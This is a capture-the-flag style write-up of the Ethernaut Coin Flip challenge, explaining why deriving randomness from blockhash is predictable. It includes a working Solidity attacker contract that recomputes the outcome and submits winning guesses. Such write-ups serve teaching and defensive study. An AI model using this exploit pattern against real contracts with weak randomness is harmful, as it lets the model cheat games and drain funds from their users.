# Ethernaut Challenge 03 — Coin Flip

**Difficulty:** 3  
**Platform:** Ethernaut / OpenZeppelin

## Objective

The objective of this challenge is to win 10 consecutive coin flips.

The contract uses the previous block's hash to determine whether the coin flip result is heads or tails. I need to find a way to predict the result and call `flip()` with the correct guess.

* * *

## What Was Provided?

The challenge provided the `CoinFlip` contract.

The important part of the contract was:

```solidity
function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(blockhash(block.number - 1));

    if (lastHash == blockValue) {
        revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
        consecutiveWins++;
        return true;
    } else {
        consecutiveWins = 0;
        return false;
    }
}
```

The contract uses the previous block hash and divides it by `FACTOR` to determine the result.

* * *

## Approach

### 1. Understanding the Coin Flip Logic

I first inspected how the contract calculates the coin flip result.

```solidity
uint256 blockValue = uint256(blockhash(block.number - 1));
uint256 coinFlip = blockValue / FACTOR;
bool side = coinFlip == 1 ? true : false;
```

The `FACTOR` value is:

```solidity
uint256 FACTOR =
    57896044618658097711785492504343953926634992332820282019728792003956564819968;
```

This is \(2^{255}\).

Since a `uint256` value ranges from 0 to \(2^{256}-1\), dividing the block hash by \(2^{255}\) produces either `0` or `1`.

- If the result is `1`, the side is `true`.
- If the result is `0`, the side is `false`.

So, if I could calculate the same value, I could predict the correct result.

### 2. Creating the Attacker Contract

I created another contract that uses the same calculation as the original contract.

I passed the Ethernaut CoinFlip contract address to the attacker contract's constructor.

My attacker contract was:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract c1 {
    CoinFlip _coinflip;
    uint256 lastHash;

    uint256 FACTOR =
        57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor(address addr) {
        _coinflip = CoinFlip(addr);
    }

    function _attack() public {
        uint256 blockValue = uint256(blockhash(block.number - 1));

        if (lastHash == blockValue) {
            revert();
        }

        lastHash = blockValue;
        uint256 coinFlip = blockValue / FACTOR;
        bool side = coinFlip == 1 ? true : false;

        _coinflip.flip(side);
    }
}
```

The attacker contract calculates the result using the same block hash and `FACTOR` as the original contract.

It then passes the calculated result to the original contract through:

```solidity
_coinflip.flip(side);
```

### 3. Trying to Automate the Attack Using a Loop

Initially, I thought of creating another function that would call `_attack()` 10 times using a loop.

```solidity
function attack10Times() public {
    for (uint256 i = 0; i < 10; i++) {
        _attack();
    }
}
```

However, this approach would not work.

The reason is that all 10 calls would execute inside a single transaction.

- `block.number` remains the same throughout the transaction.
- Therefore, `blockhash(block.number - 1)` returns the same hash in every iteration.
- The `lastHash` condition detects that the same hash is being used again.
- The second iteration triggers `revert()`.

This helped me understand that calling a function multiple times inside one transaction is different from making multiple transactions.

### 4. Executing the Attack Through Remix IDE

Instead of using a Solidity loop, I decided to call `_attack()` manually through Remix IDE.

I called the `_attack()` function 10 times, one transaction at a time, waiting for each transaction to be mined in a different block.

Each attack call calculated the result and passed the correct guess to the original CoinFlip contract.

After 10 successful consecutive wins, the challenge objective was achieved.

* * *

## What I Learned

### 1. Why Block Hashes Are Not Secure Randomness

The challenge uses:

```solidity
blockhash(block.number - 1)
```

to generate a coin flip result.

However, block information is publicly accessible on-chain. An attacker contract can read the same previous block hash and perform the same calculation as the target contract.

Therefore, using block hashes as a source of randomness can make a contract predictable.

### 2. Understanding `block.number`

`block.number` returns the number of the current block.

It does not change during a transaction, even if multiple functions are called internally.

This is why putting multiple `_attack()` calls inside a Solidity loop does not give each call a new block context.

### 3. Understanding `blockhash()`

```solidity
blockhash(block.number - 1)
```

returns the hash of the previous block.

The attacker contract and the target contract can access the same value when executing within the same transaction.

This allows the attacker to calculate the exact result expected by the target contract.

### 4. Why the Attack Works

The vulnerability exists because the contract relies on predictable blockchain data for randomness.

The attacker does not need to guess the result. It simply calculates the same result as the original contract and submits that value as its guess.

* * *

## Challenge Completed

Successfully achieved 10 consecutive wins by calculating the coin flip result in my attacker contract and calling the original contract with the correct guess.
